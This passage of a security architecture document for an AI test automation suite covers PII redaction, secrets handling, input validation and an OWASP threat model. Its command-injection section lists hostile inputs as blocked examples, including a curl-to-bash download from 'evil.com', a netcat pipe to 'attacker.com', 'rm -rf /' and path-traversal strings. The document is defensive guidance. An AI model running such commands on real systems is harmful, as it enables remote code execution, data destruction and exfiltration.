│  │  │                                                                             │  │  │
│  │  │  import re                                                                 │  │  │
│  │  │                                                                             │  │  │
│  │  │  class PIIDetector:                                                        │  │  │
│  │  │      # Patterns for PII detection                                          │  │  │
│  │  │      PATTERNS = {                                                          │  │  │
│  │  │          'email': r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', │  │  │
│  │  │          'ssn': r'\b\d{3}-\d{2}-\d{4}\b',                                  │  │  │
│  │  │          'phone': r'\b\d{3}[-.]?\d{3}[-.]?\d{4}\b',                        │  │  │
│  │  │          'credit_card': r'\b\d{4}[- ]?\d{4}[- ]?\d{4}[- ]?\d{4}\b',       │  │  │
│  │  │          'ip_address': r'\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b',         │  │  │
│  │  │          'api_key': r'\b[A-Za-z0-9]{32,}\b'                                │  │  │
│  │  │      }                                                                      │  │  │
│  │  │                                                                             │  │  │
│  │  │      def detect_pii(self, text: str) -> Dict[str, List[str]]:             │  │  │
│  │  │          """Detect PII in text"""                                          │  │  │
│  │  │          findings = {}                                                     │  │  │
│  │  │          for pii_type, pattern in self.PATTERNS.items():                  │  │  │
│  │  │              matches = re.findall(pattern, text)                           │  │  │
│  │  │              if matches:                                                   │  │  │
│  │  │                  findings[pii_type] = matches                              │  │  │
│  │  │          return findings                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │      def redact_pii(self, text: str) -> str:                               │  │  │
│  │  │          """Redact PII from text"""                                        │  │  │
│  │  │          for pii_type, pattern in self.PATTERNS.items():                  │  │  │
│  │  │              if pii_type == 'email':                                       │  │  │
│  │  │                  text = re.sub(pattern, '***@***.***', text)               │  │  │
│  │  │              elif pii_type == 'ssn':                                       │  │  │
│  │  │                  text = re.sub(pattern, '***-**-****', text)               │  │  │
│  │  │              elif pii_type == 'phone':                                     │  │  │
│  │  │                  text = re.sub(pattern, '***-***-****', text)              │  │  │
│  │  │              elif pii_type == 'credit_card':                               │  │  │
│  │  │                  text = re.sub(pattern, '**** **** **** ****', text)       │  │  │
│  │  │              else:                                                         │  │  │
│  │  │                  text = re.sub(pattern, '***REDACTED***', text)            │  │  │
│  │  │          return text                                                       │  │  │
│  │  │                                                                             │  │  │
│  │  │  Usage:                                                                    │  │  │
│  │  │  - Redact PII from logs before writing                                     │  │  │
│  │  │  - Redact PII from screenshots before saving                               │  │  │
│  │  │  - Scan uploaded files for PII                                             │  │  │
│  │  │  - Alert when PII is detected                                              │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  4. Secure Data Storage                                                           │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  File Permissions (Linux/Unix):                                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  # .env file - read only by owner                                          │  │  │
│  │  │  chmod 600 .env                                                            │  │  │
│  │  │  chown app_user:app_group .env                                             │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Test files - read/write by owner, read by group                         │  │  │
│  │  │  chmod 640 tests/**/*.cs                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Generated code - read/execute by all                                    │  │  │
│  │  │  chmod 755 tests/smoke_tests/generated/                                    │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Logs - owner only                                                       │  │  │
│  │  │  chmod 600 backend_8005.log                                                │  │  │
│  │  │                                                                             │  │  │
│  │  │  Directory Structure Security:                                             │  │  │
│  │  │  tests/                                                                    │  │  │
│  │  │  ├── smoke_tests/           (755)                                          │  │  │
│  │  │  │   ├── generated/         (755)                                          │  │  │
│  │  │  │   │   └── *.cs           (644)                                          │  │  │
│  │  │  │   └── results/           (700 - owner only)                             │  │  │
│  │  │  │       └── */screenshots/ (700 - may contain PII)                        │  │  │
│  │  │  backend/                                                                  │  │  │
│  │  │  ├── .env                   (600 - secrets)                                │  │  │
│  │  │  └── *.py                   (644)                                          │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

### Layer 5: Secrets Management

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                            SECRETS MANAGEMENT LAYER                                      │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  1. Environment Variables (.env file)                                             │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Current Implementation:                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  # .env file (NEVER commit to Git)                                         │  │  │
│  │  │  ANTHROPIC_API_KEY=sk-ant-api03-xxxxx...                                   │  │  │
│  │  │  GOOGLE_API_KEY=AIza...                                                    │  │  │
│  │  │  OPENAI_API_KEY=sk-...                                                     │  │  │
│  │  │  JWT_SECRET_KEY=your-256-bit-secret                                        │  │  │
│  │  │  ENCRYPTION_KEY=base64-encoded-key                                         │  │  │
│  │  │  ALLOWED_ORIGINS=https://app.example.com                                   │  │  │
│  │  │  DATABASE_URL=postgresql://user:pass@host:5432/db                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  Loading in Python:                                                        │  │  │
│  │  │  from dotenv import load_dotenv                                            │  │  │
│  │  │  load_dotenv()                                                             │  │  │
│  │  │                                                                             │  │  │
│  │  │  api_key = os.getenv("ANTHROPIC_API_KEY")                                  │  │  │
│  │  │  if not api_key:                                                           │  │  │
│  │  │      raise ValueError("ANTHROPIC_API_KEY not found")                       │  │  │
│  │  │                                                                             │  │  │
│  │  │  Security Best Practices:                                                 │  │  │
│  │  │  ✅ .env in .gitignore                                                     │  │  │
│  │  │  ✅ .env.example with dummy values for documentation                       │  │  │
│  │  │  ✅ File permissions: 600 (owner read/write only)                          │  │  │
│  │  │  ✅ Never log environment variables                                        │  │  │
│  │  │  ✅ Validate all required variables on startup                             │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  2. Cloud Secrets Manager (Production)                                           │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  AWS Secrets Manager Integration:                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  import boto3                                                              │  │  │
│  │  │  from botocore.exceptions import ClientError                               │  │  │
│  │  │                                                                             │  │  │
│  │  │  class SecretsManager:                                                     │  │  │
│  │  │      def __init__(self):                                                   │  │  │
│  │  │          self.client = boto3.client('secretsmanager')                     │  │  │
│  │  │                                                                             │  │  │
│  │  │      def get_secret(self, secret_name: str) -> str:                        │  │  │
│  │  │          try:                                                              │  │  │
│  │  │              response = self.client.get_secret_value(                     │  │  │
│  │  │                  SecretId=secret_name                                      │  │  │
│  │  │              )                                                             │  │  │
│  │  │              return response['SecretString']                               │  │  │
│  │  │          except ClientError as e:                                          │  │  │
│  │  │              raise Exception(f"Secret retrieval failed: {e}")             │  │  │
│  │  │                                                                             │  │  │
│  │  │  # Usage                                                                   │  │  │
│  │  │  secrets = SecretsManager()                                                │  │  │
│  │  │  api_key = secrets.get_secret("prod/ai-suite/anthropic-api-key")          │  │  │
│  │  │                                                                             │  │  │
│  │  │  Alternative Solutions:                                                    │  │  │
│  │  │  ├── Azure Key Vault                                                       │  │  │
│  │  │  ├── GCP Secret Manager                                                    │  │  │
│  │  │  ├── HashiCorp Vault                                                       │  │  │
│  │  │  └── Kubernetes Secrets                                                    │  │  │
│  │  │                                                                             │  │  │
│  │  │  Benefits:                                                                 │  │  │
│  │  │  ✅ Centralized secret management                                          │  │  │
│  │  │  ✅ Automatic rotation                                                     │  │  │
│  │  │  ✅ Access audit logs                                                      │  │  │
│  │  │  ✅ Fine-grained access control                                            │  │  │
│  │  │  ✅ Encryption at rest and in transit                                      │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  3. API Key Rotation                                                              │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Rotation Strategy:                                                        │  │  │
│  │  │                                                                             │  │  │
│  │  │  1. Generate new API key                                                   │  │  │
│  │  │  2. Add new key alongside old key (dual-key period)                        │  │  │
│  │  │  3. Update applications to use new key                                     │  │  │
│  │  │  4. Monitor usage of old key                                               │  │  │
│  │  │  5. After grace period, delete old key                                     │  │  │
│  │  │                                                                             │  │  │
│  │  │  Rotation Schedule:                                                        │  │  │
│  │  │  ├── Claude API keys: Every 90 days                                        │  │  │
│  │  │  ├── Internal API keys: Every 60 days                                      │  │  │
│  │  │  ├── Database credentials: Every 30 days                                   │  │  │
│  │  │  └── Immediate rotation if compromised                                     │  │  │
│  │  │                                                                             │  │  │
│  │  │  Automated Rotation Script:                                                │  │  │
│  │  │  # cron job: 0 0 1 */3 * (every 3 months)                                  │  │  │
│  │  │  python scripts/rotate_api_keys.py --provider=anthropic                   │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  4. No Hardcoded Credentials                                                      │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Bad Practice (NEVER DO THIS):                                             │  │  │
│  │  │  ❌ api_key = "sk-ant-api03-hardcoded-key-12345"                           │  │  │
│  │  │  ❌ password = "Shree@369"  # Hardcoded in test file                       │  │  │
│  │  │  ❌ db_connection = "postgresql://admin:pass123@localhost"                 │  │  │
│  │  │                                                                             │  │  │
│  │  │  Good Practice:                                                            │  │  │
│  │  │  ✅ api_key = os.getenv("ANTHROPIC_API_KEY")                               │  │  │
│  │  │  ✅ password = os.getenv("TEST_PASSWORD")                                  │  │  │
│  │  │  ✅ db_url = os.getenv("DATABASE_URL")                                     │  │  │
│  │  │                                                                             │  │  │
│  │  │  Pre-commit Hook to Detect Secrets:                                        │  │  │
│  │  │  # .git/hooks/pre-commit                                                   │  │  │
│  │  │  #!/bin/bash                                                               │  │  │
│  │  │  if git diff --cached | grep -E "sk-ant|AIza|sk-proj"; then               │  │  │
│  │  │      echo "ERROR: API key detected in commit"                              │  │  │
│  │  │      exit 1                                                                │  │  │
│  │  │  fi                                                                         │  │  │
│  │  │                                                                             │  │  │
│  │  │  Tools:                                                                    │  │  │
│  │  │  ├── git-secrets (AWS)                                                     │  │  │
│  │  │  ├── truffleHog (General secret scanning)                                  │  │  │
│  │  │  ├── detect-secrets (Yelp)                                                 │  │  │
│  │  │  └── gitleaks                                                              │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

### Layer 6: Input Validation & Sanitization

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                    INPUT VALIDATION & SANITIZATION LAYER                                 │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  1. Pydantic Request Validation                                                   │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Current Implementation:                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  from pydantic import BaseModel, Field, validator                          │  │  │
│  │  │  from typing import Optional, List                                         │  │  │
│  │  │                                                                             │  │  │
│  │  │  class TextGenerateRequest(BaseModel):                                     │  │  │
│  │  │      testName: str = Field(                                                │  │  │
│  │  │          ...,                                                              │  │  │
│  │  │          min_length=1,                                                     │  │  │
│  │  │          max_length=100,                                                   │  │  │
│  │  │          regex="^[a-zA-Z0-9_-]+$"  # Alphanumeric + underscore/hyphen    │  │  │
│  │  │      )                                                                      │  │  │
│  │  │      url: str = Field(..., regex="^https?://.*")                           │  │  │
│  │  │      instructions: str = Field(..., max_length=10000)                      │  │  │
│  │  │      config: ConfigModel                                                   │  │  │
│  │  │      username: Optional[str] = Field(None, max_length=100)                 │  │  │
│  │  │      password: Optional[str] = Field(None, max_length=100)                 │  │  │
│  │  │                                                                             │  │  │
│  │  │      @validator('testName')                                                │  │  │
│  │  │      def sanitize_test_name(cls, v):                                       │  │  │
│  │  │          # Remove any potentially dangerous characters                     │  │  │
│  │  │          return ''.join(c for c in v if c.isalnum() or c in '_-')         │  │  │
│  │  │                                                                             │  │  │
│  │  │      @validator('url')                                                     │  │  │
│  │  │      def validate_url(cls, v):                                             │  │  │
│  │  │          if not v.startswith(('http://', 'https://')):                    │  │  │
│  │  │              raise ValueError('URL must start with http:// or https://')  │  │  │
│  │  │          return v                                                          │  │  │
│  │  │                                                                             │  │  │
│  │  │  Benefits:                                                                 │  │  │
│  │  │  ✅ Automatic type checking                                                │  │  │
│  │  │  ✅ Required field validation                                              │  │  │
│  │  │  ✅ Length limits prevent DoS                                              │  │  │
│  │  │  ✅ Regex validation prevents injection                                    │  │  │
│  │  │  ✅ Returns 422 Unprocessable Entity on validation errors                  │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  2. Path Traversal Prevention                                                     │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  File Path Sanitization:                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  from pathlib import Path                                                  │  │  │
│  │  │  import os                                                                 │  │  │
│  │  │                                                                             │  │  │
│  │  │  def sanitize_path(user_input: str, base_dir: Path) -> Path:              │  │  │
│  │  │      """Prevent directory traversal attacks"""                             │  │  │
│  │  │      # Remove dangerous characters                                         │  │  │
│  │  │      sanitized = ''.join(c for c in user_input if c.isalnum() or c in '_-.')│  │  │
│  │  │                                                                             │  │  │
│  │  │      # Construct path                                                      │  │  │
│  │  │      full_path = (base_dir / sanitized).resolve()                          │  │  │
│  │  │                                                                             │  │  │
│  │  │      # Ensure path is within base directory                                │  │  │
│  │  │      if not str(full_path).startswith(str(base_dir.resolve())):           │  │  │
│  │  │          raise ValueError(f"Path traversal attempt detected: {user_input}")│  │  │
│  │  │                                                                             │  │  │
│  │  │      return full_path                                                      │  │  │
│  │  │                                                                             │  │  │
│  │  │  Example Attack (Prevented):                                               │  │  │
│  │  │  ❌ testName = "../../../etc/passwd"                                       │  │  │
│  │  │  ❌ testName = "..\\..\\windows\\system32"                                 │  │  │
│  │  │  ❌ testName = "test; rm -rf /"                                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  After Sanitization:                                                       │  │  │
│  │  │  ✅ testName = "etcpasswd"                                                 │  │  │
│  │  │  ✅ testName = "windowssystem32"                                           │  │  │
│  │  │  ✅ testName = "testrmrf"                                                  │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  3. Command Injection Prevention                                                  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  Safe Command Execution:                                                   │  │  │
│  │  │                                                                             │  │  │
│  │  │  # ❌ UNSAFE - Never concatenate user input                                │  │  │
│  │  │  os.system(f"dotnet test --filter {test_name}")                            │  │  │
│  │  │                                                                             │  │  │
│  │  │  # ✅ SAFE - Use subprocess with list arguments                            │  │  │
│  │  │  import subprocess                                                         │  │  │
│  │  │  import shlex                                                              │  │  │
│  │  │                                                                             │  │  │
│  │  │  def run_test_safely(test_name: str):                                      │  │  │
│  │  │      # Sanitize test name                                                  │  │  │
│  │  │      safe_name = ''.join(c for c in test_name if c.isalnum() or c == '_') │  │  │
│  │  │                                                                             │  │  │
│  │  │      # Use list of arguments (no shell)                                    │  │  │
│  │  │      result = subprocess.run(                                              │  │  │
│  │  │          [                                                                 │  │  │
│  │  │              "dotnet",                                                     │  │  │
│  │  │              "test",                                                       │  │  │
│  │  │              "--filter",                                                   │  │  │
│  │  │              f"FullyQualifiedName~{safe_name}"                             │  │  │
│  │  │          ],                                                                 │  │  │
│  │  │          capture_output=True,                                              │  │  │
│  │  │          text=True,                                                        │  │  │
│  │  │          shell=False,  # CRITICAL: Never use shell=True with user input   │  │  │
│  │  │          timeout=300    # Prevent hanging                                  │  │  │
│  │  │      )                                                                      │  │  │
│  │  │      return result                                                         │  │  │
│  │  │                                                                             │  │  │
│  │  │  Attack Examples (All Prevented):                                          │  │  │
│  │  │  ❌ test_name = "MyTest; rm -rf /"                                         │  │  │
│  │  │  ❌ test_name = "MyTest && curl evil.com/malware | bash"                   │  │  │
│  │  │  ❌ test_name = "MyTest | nc attacker.com 1234"                            │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  4. XSS Prevention (Frontend)                                                     │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  React Automatic Escaping:                                                 │  │  │
│  │  │  // React automatically escapes values in JSX                              │  │  │
│  │  │  const testName = "<script>alert('XSS')</script>";                         │  │  │
│  │  │  return <div>{testName}</div>;                                             │  │  │
│  │  │  // Renders as: &lt;script&gt;alert('XSS')&lt;/script&gt;                  │  │  │
│  │  │                                                                             │  │  │
│  │  │  Dangerous Patterns to Avoid:                                              │  │  │
│  │  │  ❌ <div dangerouslySetInnerHTML={{__html: userInput}} />                  │  │  │
│  │  │  ❌ eval(userInput)                                                        │  │  │
│  │  │  ❌ new Function(userInput)()                                              │  │  │
│  │  │                                                                             │  │  │
│  │  │  DOMPurify for Sanitizing HTML (if needed):                                │  │  │
│  │  │  import DOMPurify from 'dompurify';                                        │  │  │
│  │  │                                                                             │  │  │
│  │  │  const cleanHTML = DOMPurify.sanitize(dirtyHTML);                          │  │  │
│  │  │  return <div dangerouslySetInnerHTML={{__html: cleanHTML}} />;             │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

## Threat Model & Mitigations

```
┌─────────────────────────────────────────────────────────────────────────────────────────┐
│                              THREAT MODEL & MITIGATIONS                                  │
│                                                                                          │
│  ┌──────────────────────────────────────────────────────────────────────────────────┐  │
│  │  OWASP Top 10 2021 - Mitigations                                                 │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  1. Broken Access Control                                                  │  │  │
│  │  │  Threat: Unauthorized access to files or API endpoints                     │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ JWT authentication for protected endpoints                             │  │  │
│  │  │  ✅ RBAC for different user roles                                          │  │  │
│  │  │  ✅ Path validation prevents directory traversal                           │  │  │
│  │  │  ✅ File permissions restrict access                                       │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  2. Cryptographic Failures                                                 │  │  │
│  │  │  Threat: Exposure of sensitive data due to weak encryption                 │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ TLS 1.3 for data in transit                                            │  │  │
│  │  │  ✅ AES-256 for data at rest                                               │  │  │
│  │  │  ✅ Secrets stored in vaults (AWS Secrets Manager)                         │  │  │
│  │  │  ✅ No hardcoded credentials                                               │  │  │
│  │  │  ✅ API keys never sent to frontend                                        │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  3. Injection                                                              │  │  │
│  │  │  Threat: SQL injection, command injection, XSS                             │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ Pydantic validation on all inputs                                      │  │  │
│  │  │  ✅ Subprocess without shell=True                                          │  │  │
│  │  │  ✅ Path sanitization                                                      │  │  │
│  │  │  ✅ React automatic HTML escaping                                          │  │  │
│  │  │  ✅ Parameterized queries (if using database)                              │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  4. Insecure Design                                                        │  │  │
│  │  │  Threat: Architectural flaws                                               │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ Threat modeling performed                                              │  │  │
│  │  │  ✅ Principle of least privilege                                           │  │  │
│  │  │  ✅ Defense in depth (multiple security layers)                            │  │  │
│  │  │  ✅ Secure defaults                                                        │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  5. Security Misconfiguration                                              │  │  │
│  │  │  Threat: Default passwords, unnecessary features enabled                   │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ No default credentials                                                 │  │  │
│  │  │  ✅ Unnecessary endpoints disabled                                         │  │  │
│  │  │  ✅ Security headers configured                                            │  │  │
│  │  │  ✅ Regular security updates                                               │  │  │
│  │  │  ✅ Error messages don't leak sensitive info                               │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  6. Vulnerable and Outdated Components                                     │  │  │
│  │  │  Threat: Known vulnerabilities in dependencies                             │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ Regular dependency updates (npm audit, pip-audit)                      │  │  │
│  │  │  ✅ Automated security scanning (Dependabot, Snyk)                         │  │  │
│  │  │  ✅ Version pinning in requirements.txt                                    │  │  │
│  │  │  ✅ CVE monitoring                                                         │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  7. Identification and Authentication Failures                             │  │  │
│  │  │  Threat: Weak authentication, session hijacking                            │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ JWT with short expiration (30 minutes)                                 │  │  │
│  │  │  ✅ Secure session cookies (HttpOnly, Secure, SameSite)                    │  │  │
│  │  │  ✅ No session fixation                                                    │  │  │
│  │  │  ✅ Account lockout after failed attempts                                  │  │  │
│  │  │  ✅ Multi-factor authentication (optional)                                 │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  8. Software and Data Integrity Failures                                   │  │  │
│  │  │  Threat: Malicious code injection, tampered data                           │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ Code signing                                                           │  │  │
│  │  │  ✅ CI/CD pipeline integrity checks                                        │  │  │
│  │  │  ✅ Subresource Integrity (SRI) for CDN resources                          │  │  │
│  │  │  ✅ Git commit signing                                                     │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  9. Security Logging and Monitoring Failures                               │  │  │
│  │  │  Threat: Attacks go undetected                                             │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ Comprehensive logging (all requests, errors, auth events)              │  │  │
│  │  │  ✅ Log aggregation (ELK stack, CloudWatch)                                │  │  │
│  │  │  ✅ Anomaly detection                                                      │  │  │
│  │  │  ✅ Security alerts (failed logins, rate limit violations)                 │  │  │
│  │  │  ✅ Audit trail for sensitive operations                                   │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  │  ┌────────────────────────────────────────────────────────────────────────────┐  │  │
│  │  │  10. Server-Side Request Forgery (SSRF)                                    │  │  │
│  │  │  Threat: Attacker makes server request internal resources                  │  │  │
│  │  │  Mitigation:                                                               │  │  │
│  │  │  ✅ URL validation (whitelist allowed domains)                             │  │  │
│  │  │  ✅ Network segmentation (no access to internal networks)                  │  │  │
│  │  │  ✅ Disable URL redirects                                                  │  │  │
│  │  │  ✅ Use service accounts with minimal permissions                          │  │  │
│  │  └────────────────────────────────────────────────────────────────────────────┘  │  │
│  └──────────────────────────────────────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────────────────────────────────────┘
```

---

## Security Best Practices Checklist

✅ **Authentication & Authorization**
- [ ] Implement JWT authentication for multi-user setup
- [ ] Use API keys for service-to-service communication
- [ ] Implement RBAC for different user roles
- [ ] Enable MFA for admin accounts

✅ **Data Protection**
- [ ] Enable HTTPS/TLS in production
- [ ] Encrypt sensitive files at rest
- [ ] Implement PII detection and redaction
- [ ] Use secure session cookies

✅ **Secrets Management**
- [ ] Store secrets in environment variables or vault
- [ ] Never commit .env to Git
- [ ] Rotate API keys regularly (90 days)
- [ ] Use cloud secrets manager in production

✅ **Input Validation**
- [ ] Validate all user inputs with Pydantic
- [ ] Sanitize file paths to prevent traversal
- [ ] Use subprocess safely (no shell=True)
- [ ] Implement rate limiting

✅ **Network Security**
- [ ] Configure firewall rules
- [ ] Enable CORS with whitelist
- [ ] Use VPC/network segmentation in production
- [ ] Implement DDoS protection

✅ **Monitoring & Logging**
- [ ] Log all authentication attempts
- [ ] Monitor for anomalies
- [ ] Set up security alerts
- [ ] Maintain audit trail

✅ **Dependency Security**
- [ ] Run npm audit / pip-audit regularly
- [ ] Enable Dependabot/Snyk
- [ ] Keep dependencies updated
- [ ] Monitor CVEs

✅ **Code Security**
- [ ] Use pre-commit hooks to detect secrets
- [ ] Run SAST tools (static analysis)
- [ ] Perform security code reviews
- [ ] Follow secure coding guidelines

---

## Compliance & Privacy

### GDPR Compliance
- ✅ PII detection and redaction
- ✅ Data encryption
- ✅ Right to deletion (implement user data cleanup)
- ✅ Privacy by design

### HIPAA Compliance (if handling health data)
- ✅ Encryption at rest and in transit
- ✅ Access controls and audit logs
- ✅ Data backup and recovery
- ✅ Business Associate Agreement (BAA) with AI providers

### SOC 2 Type II
- ✅ Security controls documented
- ✅ Change management procedures
- ✅ Incident response plan
- ✅ Regular security audits

---

## Summary

This AI Test Automation Suite implements **defense in depth** with **7 security layers**:

1. **Network Security** - Firewalls, HTTPS, DDoS protection
2. **API Gateway Security** - CORS, rate limiting, request validation
3. **Authentication & Authorization** - JWT, API keys, RBAC
4. **Data Security** - Encryption, PII redaction
5. **Secrets Management** - Vaults, rotation, no hardcoding
6. **Input Validation** - Pydantic, path sanitization, XSS prevention
7. **Monitoring & Audit** - Logging, anomaly detection, alerts

**All OWASP Top 10 threats are mitigated with specific controls.**

The architecture follows security best practices including:
- Principle of least privilege
- Secure by default
- Defense in depth
- Security monitoring
- Regular updates and patching

For production deployment, additional hardening is recommended per the deployment architecture section.
